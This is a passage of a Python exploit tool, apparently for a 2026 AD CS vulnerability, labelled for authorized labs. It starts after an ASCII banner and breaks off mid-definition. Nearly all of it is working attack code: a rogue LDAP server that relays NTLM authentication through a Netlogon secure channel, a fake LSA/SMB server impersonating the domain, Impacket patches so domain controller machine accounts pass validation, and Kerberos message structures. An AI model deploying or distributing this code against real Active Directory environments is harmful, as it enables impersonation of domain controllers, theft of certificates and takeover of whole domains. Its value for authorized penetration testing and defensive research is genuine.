 ████╗ ████║██╔═══██╗██╔══██╗██╔══██╗██║██╔════╝ ██╔══██╗████╗  ██║
 ██╔████╔██║██║   ██║██████╔╝██████╔╝██║██║  ███╗███████║██╔██╗ ██║
 ██║╚██╔╝██║██║   ██║██╔══██╗██╔══██╗██║██║   ██║██╔══██║██║╚██╗██║
 ██║ ╚═╝ ██║╚██████╔╝██║  ██║██║  ██║██║╚██████╔╝██║  ██║██║ ╚████║
 ╚═╝     ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝
{WHITE}      CVE-2026-54121 · AD CS CDC-REDIRECT VALIDATION
                         [ MORRIGAN-ADCS ]
{GRAY}      AraizCorp Offensive Security · authorized labs only{RESET}
"""

REQUIRED_IMPORTS = ("impacket", "cryptography", "asn1crypto", "Cryptodome", "pyasn1")

def tcp_probe(host, port, timeout=1.5):
    try:
        with socket.create_connection((host, port), timeout):
            return True
    except OSError:
        return False

def preflight_report(dc_ip, ca_ip=None, listener=None):
    deps = {name: importlib.util.find_spec(name) is not None for name in REQUIRED_IMPORTS}
    ports = {str(p): tcp_probe(dc_ip, p) for p in (53, 88, 135, 389, 445, 636)}
    callback = listener or detect_ip(dc_ip)
    privileged = not hasattr(os, "geteuid") or os.geteuid() == 0
    local_ports = {str(p): not tcp_probe("127.0.0.1", p, .15) for p in (389, 445)}
    ca_host = ca_ip or dc_ip
    report = {"dependencies": deps, "dc_ports": ports,
              "ca_rpc": {"135": tcp_probe(ca_host, 135), "445": tcp_probe(ca_host, 445)},
              "listener": callback, "privileged": privileged, "local_ports_free": local_ports}
    report["ready"] = all(deps.values()) and privileged and bool(callback) and all(local_ports.values())
    return report

def print_preflight(report):
    for name, ok in report["dependencies"].items():
        print(f"{GREEN if ok else RED}[{'+' if ok else '-'}]{RESET} dependency {name}: {'ready' if ok else 'missing'}")
    for port, ok in report["dc_ports"].items():
        print(f"{GREEN if ok else YELLOW}[{'+' if ok else '!'}]{RESET} DC port {port}: {'reachable' if ok else 'unreachable'}")
    for port, free in report["local_ports_free"].items():
        print(f"{GREEN if free else RED}[{'+' if free else '-'}]{RESET} local port {port}: {'free' if free else 'busy'}")
    print(f"{GREEN if report['privileged'] else RED}[{'+' if report['privileged'] else '-'}]{RESET} privileged bind: {report['privileged']}")
    print(f"{GREEN if report['listener'] else RED}[{'+' if report['listener'] else '-'}]{RESET} callback address: {report['listener'] or 'not detected'}")


def _debug(message):
    if DEBUG:
        print(f"[DEBUG] {message}", file=sys.stderr, flush=True)


def _error_name(code):
    try:
        value = int(code) & 0xFFFFFFFF
    except Exception:
        return None
    for table, label in ((nt_errors.ERROR_MESSAGES, "NTSTATUS"),
                         (system_errors.ERROR_MESSAGES, "Win32")):
        if value in table:
            entry = table[value]
            name = entry[0] if isinstance(entry, tuple) else str(entry)
            return f"{label} 0x{value:08x} ({name})"
    # HRESULT_FROM_WIN32 encodes the Win32 value in the low 16 bits.
    if ((value >> 16) & 0x1FFF) == 7:
        win32 = value & 0xFFFF
        entry = system_errors.ERROR_MESSAGES.get(win32)
        name = entry[0] if isinstance(entry, tuple) else str(entry) if entry else "unknown"
        return f"HRESULT 0x{value:08x} (Win32 {win32}: {name})"
    return f"error 0x{value:08x}"


def _cert_disposition(code):
    value = int(code) & 0xFFFFFFFF
    names = {
        0: "CR_DISP_INCOMPLETE",
        1: "CR_DISP_ERROR",
        2: "CR_DISP_DENIED",
        3: "CR_DISP_ISSUED",
        4: "CR_DISP_ISSUED_OUT_OF_BAND",
        5: "CR_DISP_UNDER_SUBMISSION",
        6: "CR_DISP_REVOKED",
    }
    if value in names:
        return f"{value} ({names[value]})"
    return _error_name(value)


def _exception_codes(exc):
    found = []
    for name in ("error_code", "status", "hresult", "winerror"):
        value = getattr(exc, name, None)
        if value is not None:
            decoded = _error_name(value)
            if decoded and decoded not in found:
                found.append(decoded)
    for name in ("getErrorCode", "get_error_code"):
        method = getattr(exc, name, None)
        if callable(method):
            try:
                decoded = _error_name(method())
                if decoded and decoded not in found:
                    found.append(decoded)
            except Exception:
                pass
    return found


def _debug_exception(stage, exc):
    if not DEBUG:
        return
    _debug(f"{stage}: {type(exc).__module__}.{type(exc).__name__}: {exc!r}")
    for decoded in _exception_codes(exc):
        _debug(f"{stage}: {decoded}")
    if exc.__cause__ is not None:
        _debug(f"{stage}: cause={type(exc.__cause__).__name__}: {exc.__cause__!r}")
    if exc.__context__ is not None and exc.__context__ is not exc.__cause__:
        _debug(f"{stage}: context={type(exc.__context__).__name__}: {exc.__context__!r}")
    traceback.print_exception(type(exc), exc, exc.__traceback__, file=sys.stderr)


def _thread_entry(stage, target, *args):
    _debug(f"{stage}: starting")
    try:
        target(*args)
    except Exception as exc:
        print(f"[!] {stage} failed: {exc}", file=sys.stderr, flush=True)
        _debug_exception(f"{stage} failed", exc)
        # Preserve the original thread behavior and traceback when debugging is off.
        raise


def bin2sid(r):
    rev, n = struct.unpack(">BB", r[:2])
    auth = struct.unpack(">Q", b"\x00\x00" + r[2:8])[0]
    return f"S-{rev}-{auth}-" + "-".join(str(struct.unpack("<I", r[8+i*4:12+i*4])[0]) for i in range(n))

def dns2dn(d): return ",".join(f"DC={p}" for p in d.split("."))
def dns2nb(d): return d.split(".")[0].upper()
def compute_nthash(pw): return MD4.new(pw.encode("utf-16-le")).hexdigest()
def hdigest(data, algo):
    d = hashes.Hash(algo()); d.update(data); return d.finalize()

def _bl(n):
    if n < 0x80: return bytes([n])
    o = b""
    while n: o = bytes([n & 0xFF]) + o; n >>= 8
    return bytes([0x80 | len(o)]) + o

def _bi(n):
    if n == 0: return b"\x02\x01\x00"
    o = b""
    while n: o = bytes([n & 0xFF]) + o; n >>= 8
    if o[0] & 0x80: o = b"\x00" + o
    return b"\x02" + _bl(len(o)) + o

def _bo(d):
    if isinstance(d, str): d = d.encode()
    return b"\x04" + _bl(len(d)) + d

def _bs(i): return b"\x30" + _bl(len(i)) + i
def _bst(i): return b"\x31" + _bl(len(i)) + i
def _be(n): return b"\x0a\x01" + bytes([n])

def _lm(mid, tag, p): return _bs(_bi(mid) + bytes([tag]) + _bl(len(p)) + p)
def _lbr(mid, rc=0, cr=None):
    i = _be(rc) + _bo("") + _bo("")
    if cr: i += b"\x87" + _bl(len(cr)) + cr
    return _lm(mid, 0x61, i)

def _lse(mid, dn, attrs):
    al = b""
    for k, vs in attrs.items():
        ve = b""
        for v in vs: ve += _bo(v if isinstance(v, bytes) else v.encode())
        al += _bs(_bo(k) + _bst(ve))
    return _lm(mid, 0x64, _bo(dn) + _bs(al))

def _lsd(mid, rc=0): return _lm(mid, 0x65, _be(rc) + _bo("") + _bo(""))

def _dl(d, o):
    f = d[o]; o += 1
    if f < 0x80: return f, o
    nb = f & 0x7F; l = 0
    for i in range(nb): l = (l << 8) | d[o + i]
    return l, o + nb

def _plh(d):
    _, o = _dl(d, 1); il, o = _dl(d, o + 1)
    mid = int.from_bytes(d[o:o + il], "big"); o += il
    tag = d[o]; pl, o = _dl(d, o + 1)
    return mid, tag, d[o:o + pl]

def _challenge():
    c = ntlm.NTLMAuthChallenge()
    fl = (ntlm.NTLMSSP_NEGOTIATE_UNICODE | ntlm.NTLM_NEGOTIATE_OEM | ntlm.NTLMSSP_NEGOTIATE_NTLM |
          ntlm.NTLMSSP_NEGOTIATE_TARGET_INFO | ntlm.NTLMSSP_TARGET_TYPE_DOMAIN |
          ntlm.NTLMSSP_NEGOTIATE_VERSION | ntlm.NTLMSSP_NEGOTIATE_EXTENDED_SESSIONSECURITY |
          ntlm.NTLMSSP_REQUEST_TARGET | ntlm.NTLMSSP_NEGOTIATE_56 |
          ntlm.NTLMSSP_NEGOTIATE_128 | ntlm.NTLMSSP_NEGOTIATE_KEY_EXCH)
    return fl, c

def build_challenge(dnb, ddns, hnb, hdns, chal):
    fl, c = _challenge()
    c["flags"] = fl; c["challenge"] = chal
    db = dnb.encode("utf-16-le")
    c["domain_name"] = db; c["domain_len"] = len(db); c["domain_max_len"] = len(db); c["domain_offset"] = 56
    av = ntlm.AV_PAIRS()
    av[ntlm.NTLMSSP_AV_DOMAINNAME] = dnb.encode("utf-16-le")
    av[ntlm.NTLMSSP_AV_DNS_DOMAINNAME] = ddns.encode("utf-16-le")
    av[ntlm.NTLMSSP_AV_HOSTNAME] = hnb.encode("utf-16-le")
    av[ntlm.NTLMSSP_AV_DNS_HOSTNAME] = hdns.encode("utf-16-le")
    av[ntlm.NTLMSSP_AV_TIME] = struct.pack("<q", 116444736000000000 + calendar.timegm(time.gmtime()) * 10000000)
    c["TargetInfoFields"] = av; c["TargetInfoFields_len"] = len(av)
    c["TargetInfoFields_max_len"] = len(av); c["TargetInfoFields_offset"] = 56 + len(db)
    c["Version"] = b"\x0a\x00\x00\x00\x00\x00\x00\x0f"; c["VersionLen"] = 8
    return c.getData()

def truncate_key(value, ksz):
    out = b""; n = 0
    while len(out) < ksz:
        cd = hdigest(bytes([n]) + value, hashes.SHA1)
        if len(out) + len(cd) > ksz: out += cd[:ksz - len(out)]; break
        out += cd; n += 1
    return out

def e2i(v):
    if isinstance(v, int): return v
    try: return int(v)
    except: return v.value if hasattr(v, 'value') else int(str(v))

def dns_resolve(hostname, nameserver):
    try:
        import dns.resolver
        r = dns.resolver.Resolver(configure=False)
        r.nameservers = [nameserver]
        r.timeout = 5; r.lifetime = 5
        return str(r.resolve(hostname, "A")[0])
    except Exception as exc:
        _debug_exception(f"DNS A lookup {hostname!r} via {nameserver}", exc)
        return None

def detect_ip(dc_ip):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2)
        s.connect((dc_ip, 445)); ip = s.getsockname()[0]; s.close(); return ip
    except Exception as exc:
        _debug_exception(f"Listener address detection via {dc_ip}:445", exc)
        return None

def ldap_connect(dc_ip, domain, username, password, lmhash, nthash, base_dn, use_ldap=False):
    scheme = "ldap" if use_ldap else "ldaps"
    try:
        _debug(f"LDAP: connecting via {scheme.upper()} to {dc_ip}")
        conn = impacket_ldap.LDAPConnection(f"{scheme}://{dc_ip}", base_dn, dc_ip)
        conn.login(username, password, domain, lmhash, nthash)
        _debug(f"LDAP: {scheme.upper()} authentication succeeded")
        return conn
    except Exception as exc:
        _debug_exception(f"LDAP {scheme.upper()} connection", exc)
        if not use_ldap:
            try:
                _debug(f"LDAP: falling back to LDAP on {dc_ip}")
                conn = impacket_ldap.LDAPConnection(f"ldap://{dc_ip}", base_dn, dc_ip)
                conn.login(username, password, domain, lmhash, nthash)
                _debug("LDAP: fallback authentication succeeded")
                return conn
            except Exception as fallback_exc:
                _debug_exception("LDAP fallback connection", fallback_exc)
    return None

def ldap_query(conn, base, filt, attrs, scope=None):
    sc = scope or Scope('wholeSubtree')
    try: results = conn.search(searchBase=base, searchFilter=filt, attributes=attrs, scope=sc)
    except Exception as exc:
        _debug_exception(f"LDAP search base={base!r} filter={filt!r}", exc)
        return []
    entries = []
    for item in results:
        if not hasattr(item, 'getComponentByName'): continue
        try: item['objectName']
        except: continue
        entry = {}
        for attr in item['attributes']:
            key = str(attr['type'])
            vals = [bytes(v) for v in attr['vals']]
            if len(vals) == 1:
                try: entry[key] = vals[0].decode('utf-8')
                except: entry[key] = vals[0]
            else:
                entry[key] = vals
        entries.append(entry)
    return entries

def ldap_query_one(conn, base, filt, attrs):
    entries = ldap_query(conn, base, filt, attrs)
    return entries[0] if entries else None


class NLOracle:
    def __init__(self, dcip, cname, chash, cdom):
        self.dcip, self.cname, self.chash = dcip, cname, unhexlify(chash)
        self.cdom = cdom; self.name = cname.rstrip("$"); self.dce = self.auth = None

    def setup(self):
        _debug(f"Netlogon: resolving NRPC endpoint on {self.dcip}")
        b = epm.hept_map(self.dcip, nrpc.MSRPC_UUID_NRPC,
                         dataRepresentation=rpcrt.DCERPC.NDRSyntax, protocol='ncacn_ip_tcp')
        t = transport.DCERPCTransportFactory(b); d = t.get_dce_rpc(); d.connect()
        syn = uuid.bin_to_uuidtup(rpcrt.DCERPC.NDRSyntax)
        d.bind(nrpc.MSRPC_UUID_NRPC, transfer_syntax=syn)
        cc = os.urandom(8)
        _debug(f"Netlogon: NetrServerReqChallenge for workstation {self.name}")
        r = nrpc.hNetrServerReqChallenge(d, "", self.name + "\x00", cc)
        sk = nrpc.ComputeSessionKeyStrongKey(None, cc, r["ServerChallenge"], self.chash)
        cr = nrpc.ComputeNetlogonCredential(cc, sk)
        _debug(f"Netlogon: NetrServerAuthenticate3 secure-channel account {self.cname}")
        nrpc.hNetrServerAuthenticate3(d, "\x00", self.cname + "\x00",
            nrpc.NETLOGON_SECURE_CHANNEL_TYPE.WorkstationSecureChannel,
            self.name + "\x00", cr, 0x600FFFFF)
        d.set_credentials(self.cname, "", self.cdom)
        d.set_auth_type(rpcrt.RPC_C_AUTHN_NETLOGON)
        d.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
        d.bind(nrpc.MSRPC_UUID_NRPC, alter=1, transfer_syntax=syn)
        a = nrpc.ComputeNetlogonAuthenticator(cr, sk)
        d.set_session_key(sk)
        resp = nrpc.hNetrLogonGetCapabilities(d, "", self.name, a)
        self.auth = resp['ReturnAuthenticator']; self.dce = d
        _debug("Netlogon: secure channel established")

    def validate(self, blob, challenge):
        am = ntlm.NTLMAuthChallengeResponse(); am.fromString(blob)
        r = nrpc.NetrLogonSamLogonWithFlags()
        r["LogonServer"] = "\x00"; r["ComputerName"] = self.name + "\x00"
        r["ValidationLevel"] = nrpc.NETLOGON_VALIDATION_INFO_CLASS.NetlogonValidationSamInfo4
        r["LogonLevel"] = nrpc.NETLOGON_LOGON_INFO_CLASS.NetlogonNetworkTransitiveInformation
        r["LogonInformation"]["tag"] = r["LogonLevel"]
        ident = r["LogonInformation"]["LogonNetworkTransitive"]["Identity"]
        ident["LogonDomainName"] = am["domain_name"].decode("utf-16le")
        ident["ParameterControl"] = 0x800 | 0x20
        ident["UserName"] = am["user_name"].decode("utf-16le"); ident["Workstation"] = ""
        _debug(f"Netlogon: validating {ident['LogonDomainName']}\\{ident['UserName']} "
               f"(ParameterControl=0x{int(ident['ParameterControl']):x})")
        r["LogonInformation"]["LogonNetworkTransitive"]["LmChallenge"] = challenge
        r["LogonInformation"]["LogonNetworkTransitive"]["NtChallengeResponse"] = am["ntlm"]
        r["LogonInformation"]["LogonNetworkTransitive"]["LmChallengeResponse"] = am["lanman"]
        r["Authenticator"] = self.auth
        r["ReturnAuthenticator"]["Credential"] = b"\x00"*8
        r["ReturnAuthenticator"]["Timestamp"] = 0; r["ExtraFlags"] = 0
        resp = self.dce.request(r)
        _debug(f"Netlogon: validation returned {_error_name(resp['ErrorCode'])}")
        sk = ntlm.generateEncryptedSessionKey(
            resp["ValidationInformation"]["ValidationSam4"]["UserSessionKey"], am["session_key"])
        return sk, resp["ErrorCode"], am["flags"]


def _patch_smb():
    S = smbserver.SimpleSMBServer
    if not hasattr(S, "setComputerAccount"):
        def _sca(self, **kw):
            c = self._SimpleSMBServer__smbConfig
            c.set("global", "server_name", kw["computer_account_name"][:-1])
            c.set("global", "server_domain", kw["computer_account_domain"])
            for k in ("computer_account_name","computer_account_hash","computer_account_aes",
                       "computer_account_password","computer_account_domain"):
                c.set("global", k, kw.get(k, "") or "")
            c.set("global", "dcip", kw["dcip"])
            self._SimpleSMBServer__server.setServerConfig(c)
            self._SimpleSMBServer__server.processConfigFile()
        S.setComputerAccount = lambda self, **kw: _sca(self, **kw)
    if not hasattr(S, "getServer"):
        S.getServer = lambda self: self._SimpleSMBServer__server

    # Fix STATUS_NOLOGON_SERVER_TRUST_ACCOUNT when the target CA is hosted on a
    # Domain Controller.  In that topology the CA authenticates back as the DC's
    # machine account, which is a server-trust account.  Fortra's current
    # Impacket sets only the K bit (0x800) in ParameterControl when validating
    # the rogue SMB NetLogon session, so the real DC rejects the server-trust
    # account with STATUS_NOLOGON_SERVER_TRUST_ACCOUNT.  Setting the E bit (0x20)
    # as well, per MS-NRPC 2.2.1.4.15, makes the DC accept both workstation and
    # DC machine accounts, so no patched/forked Impacket build is required.
    # Credits to @GregDurys (fortra/impacket PR #2239) for the fix.
    if hasattr(smbserver, "NetLogon"):
        _NL = smbserver.NetLogon
        def _fixed_logon(self, authenticateMessage, serverChallenge):
            request = nrpc.NetrLogonSamLogonWithFlags()
            request["LogonServer"] = "\x00"
            request["ComputerName"] = self.computer_name + "\x00"
            request["ValidationLevel"] = nrpc.NETLOGON_VALIDATION_INFO_CLASS.NetlogonValidationSamInfo4
            request["LogonLevel"] = nrpc.NETLOGON_LOGON_INFO_CLASS.NetlogonNetworkTransitiveInformation
            request["LogonInformation"]["tag"] = nrpc.NETLOGON_LOGON_INFO_CLASS.NetlogonNetworkTransitiveInformation
            ident = request["LogonInformation"]["LogonNetworkTransitive"]["Identity"]
            ident["LogonDomainName"] = authenticateMessage["domain_name"].decode("utf-16le")
            ident["ParameterControl"] = 0x800 | 0x20
            ident["UserName"] = authenticateMessage["user_name"].decode("utf-16le")
            ident["Workstation"] = ""
            _debug(f"Rogue SMB NetLogon: validating {ident['LogonDomainName']}\\{ident['UserName']} "
                   f"(ParameterControl=0x{int(ident['ParameterControl']):x})")
            request["LogonInformation"]["LogonNetworkTransitive"]["LmChallenge"] = serverChallenge
            request["LogonInformation"]["LogonNetworkTransitive"]["NtChallengeResponse"] = authenticateMessage["ntlm"]
            request["LogonInformation"]["LogonNetworkTransitive"]["LmChallengeResponse"] = authenticateMessage["lanman"]
            request["Authenticator"] = self.authenticator
            request["ReturnAuthenticator"]["Credential"] = b"\x00" * 8
            request["ReturnAuthenticator"]["Timestamp"] = 0
            request["ExtraFlags"] = 0
            resp = self.dce.request(request)
            _debug(f"Rogue SMB NetLogon: validation returned {_error_name(resp['ErrorCode'])}")
            signingKey = ntlm.generateEncryptedSessionKey(
                resp["ValidationInformation"]["ValidationSam4"]["UserSessionKey"],
                authenticateMessage["session_key"])
            return signingKey, resp["ErrorCode"]
        _NL.logonUserAndGetSessionKey = _fixed_logon
_patch_smb()


class LSASrv(DCERPCServer):
    UUID = ("12345778-1234-ABCD-EF00-0123456789AB", "0.0")
    def __init__(self, nb, dns, forest, guid_le, sid_s):
        DCERPCServer.__init__(self)
        self._h = b"\x00"*4 + b"LSA!" + b"\xde\xad\xbe\xef"*2
        self._nb, self._dns, self._forest, self._g, self._sid = nb, dns, forest, guid_le, sid_s
        self.addCallbacks(self.UUID, "\\PIPE\\lsarpc",
            {0:self._cl, 6:self._op, 7:self._q, 44:self._op2, 46:self._q2})
    def _u(self, s): u = lsad.RPC_UNICODE_STRING(); u["Data"] = s; return u
    def _s(self):  s = RPC_SID(); s.fromCanonical(self._sid); return s
    def _di(self):
        i = lsad.LSAPR_POLICY_DNS_DOMAIN_INFO(); i["Name"] = self._u(self._nb)
        i["DnsDomainName"] = self._u(self._dns); i["DnsForestName"] = self._u(self._forest)
        i["DomainGuid"] = self._g; i["Sid"] = self._s(); return i
    def _cl(self, d):
        r = lsad.LsarCloseResponse(); r["PolicyHandle"] = b"\x00"*20; r["ErrorCode"] = 0; return r.getData()
    def _op(self, d):
        r = lsad.LsarOpenPolicyResponse(); r["PolicyHandle"] = self._h; r["ErrorCode"] = 0; return r.getData()
    def _op2(self, d):
        r = lsad.LsarOpenPolicy2Response(); r["PolicyHandle"] = self._h; r["ErrorCode"] = 0; return r.getData()
    def _qd(self, d, cls):
        try: req = lsad.LsarQueryInformationPolicy(d); lv = int(req["InformationClass"])
        except Exception as exc:
            _debug_exception("Rogue LSA query decoding", exc)
            lv = 12
        r = cls(); info = lsad.LSAPR_POLICY_INFORMATION()
        if lv in (12, 13):
            info["tag"] = lv; info["PolicyDnsDomainInfo" if lv == 12 else "PolicyDnsDomainInfoInt"] = self._di()
        elif lv in (5, 14):
            info["tag"] = lv; ai = lsad.LSAPR_POLICY_ACCOUNT_DOM_INFO()
            ai["DomainName"] = self._u(self._nb); ai["DomainSid"] = self._s()
            info["PolicyAccountDomainInfo" if lv == 5 else "PolicyLocalAccountDomainInfo"] = ai
        elif lv == 3:
            info["tag"] = 3; pi = lsad.LSAPR_POLICY_PRIMARY_DOM_INFO()
            pi["Name"] = self._u(self._nb); pi["Sid"] = self._s(); info["PolicyPrimaryDomainInfo"] = pi
        elif lv == 6:
            info["tag"] = 6; ri = lsad.POLICY_LSA_SERVER_ROLE_INFO(); ri["LsaServerRole"] = 3
            info["PolicyServerRoleInfo"] = ri
        else:
            r["PolicyInformation"] = NULL; r["ErrorCode"] = 0xC0000022; return r.getData()
        r["PolicyInformation"] = info; r["ErrorCode"] = 0; return r.getData()
    def _q(self, d): return self._qd(d, lsad.LsarQueryInformationPolicyResponse)
    def _q2(self, d): return self._qd(d, lsad.LsarQueryInformationPolicy2Response)

def run_lsa(bind, port, nb, dns, forest, guid_le, sid_s, cname, chash, cpass, cdom, dcip):
    if not hasattr(smbserver, "NetLogon"):
        _debug("Rogue LSA/SMB preflight: installed Impacket lacks smbserver.NetLogon; "
               "the rogue SMB server cannot obtain the authenticated session key, "
               "so the CA callback is expected to fail")
    smb = smbserver.SimpleSMBServer(listenAddress=bind, listenPort=port)
    smb.setSMB2Support(True); smb.setLogFile("")
    smb.setComputerAccount(computer_account_name=cname, computer_account_hash=chash,
        computer_account_aes="", computer_account_password=cpass,
        computer_account_domain=cdom, dcip=dcip)
    cfg = smb._SimpleSMBServer__smbConfig
    cfg.set("global", "server_os", "Windows Server 2022 Standard")
    smb.getServer().setServerConfig(cfg); smb.getServer().processConfigFile()
    lsa = LSASrv(nb, dns, forest, guid_le, sid_s); lsa.daemon = True; lsa.start()
    smb.registerNamedPipe("lsarpc", ("127.0.0.1", lsa.getListenPort()))
    smb.start()


class ConnState:
    def __init__(self):
        self.fl = 0; self.ss = self.ce = self.se = None
        self.sseq = 0; self.sealed = False; self.chal = b""
    def arm(self, sk, fl):
        self.fl = fl
        self.ss = ntlm.SIGNKEY(fl, sk, "Server")
        self.ce = ARC4.new(ntlm.SEALKEY(fl, sk, "Client"))
        self.se = ARC4.new(ntlm.SEALKEY(fl, sk, "Server")); self.sealed = True

class RogueLDAP:
    def __init__(self, ddns, dnb, cname, chash, cdom, dcip, tsid_bin, edns, ecn, esam):
        self.ddns, self.dnb, self.dn = ddns, dnb, dns2dn(ddns)
        self.cname, self.chash, self.cdom, self.dcip = cname, chash, cdom, dcip
        self.tsid, self.edns, self.ecn, self.esam = tsid_bin, edns, ecn, esam
        self._hnb = cname.rstrip("$"); self._hdns = f"{self._hnb}.{ddns}"

    def _rootdse(self):
        return {"defaultNamingContext":[self.dn], "rootDomainNamingContext":[self.dn],
                "configurationNamingContext":[f"CN=Configuration,{self.dn}"],
                "schemaNamingContext":[f"CN=Schema,CN=Configuration,{self.dn}"],
                "namingContexts":[self.dn, f"CN=Configuration,{self.dn}",
                                  f"CN=Schema,CN=Configuration,{self.dn}"],
                "dnsHostName":[self._hdns],
                "ldapServiceName":[f"{self.ddns}:{self._hnb.lower()}$@{self.ddns.upper()}"],
                "supportedSASLMechanisms":["GSSAPI","GSS-SPNEGO","EXTERNAL","DIGEST-MD5"],
                "supportedLDAPVersion":["3","2"],
                "supportedCapabilities":["1.2.840.113556.1.4.800","1.2.840.113556.1.4.1670",
                                          "1.2.840.113556.1.4.1791","1.2.840.113556.1.4.1935"],
                "domainFunctionality":["7"],"forestFunctionality":["7"],
                "domainControllerFunctionality":["7"]}

    def _principal(self, sam):
        return {"objectClass":["top","person","organizationalPerson","user","computer"],
                "cn":[self.ecn or sam.rstrip("$")], "sAMAccountName":[self.esam or sam],
                "objectSid":[self.tsid], "objectGUID":[b"\x00"*16], "userAccountControl":["66048"],
                "objectCategory":[f"CN=Computer,CN=Schema,CN=Configuration,{self.dn}"],
                "dNSHostName":[self.edns],
                "servicePrincipalName":[f"HOST/{self.edns}", f"HOST/{self.ecn or self._hnb}"]}

    def _seal(self, st, pdu):
        sealed, sig = ntlm.SEAL(st.fl, st.ss, b"", pdu, pdu, st.sseq, st.se.encrypt)
        st.sseq += 1; f = sig.getData() + sealed
        return struct.pack(">I", len(f)) + f

    def _send(self, conn, st, data, do_seal):
        if do_seal and st.sealed: conn.send(self._seal(st, data))
        else: conn.send(data)

    def _handle_bind(self, conn, st, mid, od, rs):
        off = 0
        if od[off] != 0x02: return
        vl, off = _dl(od, off + 1); off += vl; off += 1
        nl2, off = _dl(od, off); off += nl2
        at = od[off]
        if at == 0xa3:
            off += 1; sl, off = _dl(od, off)
            if od[off] != 0x04: return
            ml, off = _dl(od, off + 1); mech = od[off:off+ml].decode("utf-8", errors="replace"); off += ml
            creds = b""
            if off < len(od) and od[off] == 0x04:
                cl, off = _dl(od, off + 1); creds = od[off:off+cl]
            if mech in ("GSS-SPNEGO","GSSAPI") and creds.startswith(b"NTLMSSP\x00") and len(creds) >= 12:
                mt = int.from_bytes(creds[8:12], "little")
                if mt == 1:
                    st.chal = os.urandom(8)
                    ch = build_challenge(self.dnb, self.ddns, self._hnb, self._hdns, st.chal)
                    self._send(conn, st, _lbr(mid, 14, ch), rs); return
                if mt == 3:
                    nlo = NLOracle(self.dcip, self.cname, self.chash, self.cdom)
                    try: nlo.setup(); sk, err, fl = nlo.validate(creds, st.chal)
                    except Exception as exc:
                        _debug_exception("Rogue LDAP Netlogon validation", exc)
                        self._send(conn, st, _lbr(mid, 49), rs); return
                    if err != 0:
                        _debug(f"Rogue LDAP: Netlogon rejected bind: {_error_name(err)}")
                        self._send(conn, st, _lbr(mid, 49), rs); return
                    st.arm(sk, fl)
                    self._send(conn, st, _lbr(mid, 0), rs); return
        self._send(conn, st, _lbr(mid, 0), rs)

    def _handle_search(self, conn, st, mid, od, rs):
        off = 0
        if od[off] != 0x04: return
        dl2, off = _dl(od, off + 1); bdn = od[off:off+dl2].decode("utf-8", errors="replace")
        if bdn == "":
            self._send(conn, st, _lse(mid, "", self._rootdse()), rs)
            self._send(conn, st, _lsd(mid, 0), rs); return
        sam = self.esam or "X$"
        fr = bdn.split(",")[0]
        if "=" in fr:
            cv = fr.split("=", 1)[1]
            sam = cv if cv.endswith("$") else cv + "$"
        self._send(conn, st, _lse(mid, bdn, self._principal(sam)), rs)
        self._send(conn, st, _lsd(mid, 0), rs)

    def _dispatch(self, conn, st, msg, rs):
        mid, tag, od = _plh(msg)
        if tag == 0x60: self._handle_bind(conn, st, mid, od, rs)
        elif tag == 0x63: self._handle_search(conn, st, mid, od, rs)

    def _client(self, conn):
        conn.settimeout(30); st = ConnState(); buf = b""
        try:
            while True:
                chunk = conn.recv(8192)
                if not chunk: break
                buf += chunk
                while buf:
                    if not st.sealed:
                        if not buf or buf[0] != 0x30 or len(buf) < 2: break
                        sl, o = _dl(buf, 1); total = o + sl
                        if len(buf) < total: break
                        self._dispatch(conn, st, buf[:total], False); buf = buf[total:]
                    else:
                        if len(buf) < 4: break
                        fl = struct.unpack(">I", buf[:4])[0]
                        if len(buf) < 4 + fl: break
                        framed = buf[4:4+fl]; buf = buf[4+fl:]
                        plain = st.ce.encrypt(framed[16:])
                        p = 0
                        while p < len(plain):
                            if plain[p] != 0x30: break
                            sl2, so = _dl(plain, p + 1); t = so + sl2
                            if p + t > len(plain): break
                            self._dispatch(conn, st, plain[p:p+t], True); p += t
        except Exception as exc:
            _debug_exception("Rogue LDAP client", exc)
        finally:
            try: conn.close()
            except Exception as exc:
                _debug_exception("Rogue LDAP client close", exc)

    def serve(self, bind="0.0.0.0", port=389):
        _debug(f"Rogue LDAP: binding {bind}:{port}")
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((bind, port)); s.listen(8)
        while True:
            conn, _ = s.accept()
            threading.Thread(target=self._client, args=(conn,), daemon=True).start()


class _NameType:
    PRINCIPAL = 1; SRV_INST = 2

class _SeqGS(core.SequenceOf):
    _child_spec = core.GeneralString

class _PrincipalName(core.Sequence):
    _fields = [("name-type", core.Integer, {"tag_type": TAG, "tag": 0}),
               ("name-string", _SeqGS, {"tag_type": TAG, "tag": 1})]

class _EncType:
    AES256 = 18; AES128 = 17

class _KDCOpts(core.BitString):
    _map = {1:"forwardable", 8:"renewable", 27:"renewable-ok"}

class _EncData(core.Sequence):
    _fields = [("etype", core.Integer, {"tag_type":TAG,"tag":0}),
               ("kvno", core.Integer, {"tag_type":TAG,"tag":1,"optional":True}),
               ("cipher", core.OctetString, {"tag_type":TAG,"tag":2})]

class _Ticket(core.Sequence):
    explicit = (APPLICATION, 1)
    _fields = [("tkt-vno", core.Integer, {"tag_type":TAG,"tag":0}),
               ("realm", core.GeneralString, {"tag_type":TAG,"tag":1}),
               ("sname", _PrincipalName, {"tag_type":TAG,"tag":2}),
               ("enc-part", _EncData, {"tag_type":TAG,"tag":3})]

class _SeqTicket(core.SequenceOf): _child_spec = _Ticket
class _SeqEnc(core.SequenceOf): _child_spec = core.Integer

class _PaData(core.Sequence):
    _fields = [("padata-type", core.Integer, {"tag_type":TAG,"tag":1}),
               ("padata-value", core.OctetString, {"tag_type":TAG,"tag":2})]

class _MethodData(core.SequenceOf): _child_spec = _PaData

class _KdcReqBody(core.Sequence):
    _fields = [("kdc-options", _KDCOpts, {"tag_type":TAG,"tag":0}),
               ("cname", _PrincipalName, {"tag_type":TAG,"tag":1,"optional":True}),
               ("realm", core.GeneralString, {"tag_type":TAG,"tag":2}),
               ("sname", _PrincipalName, {"tag_type":TAG,"tag":3,"optional":True}),
               ("till", core.GeneralizedTime, {"tag_type":TAG,"tag":5,"optional":True}),
               ("rtime", core.GeneralizedTime, {"tag_type":TAG,"tag":6,"optional":True}),
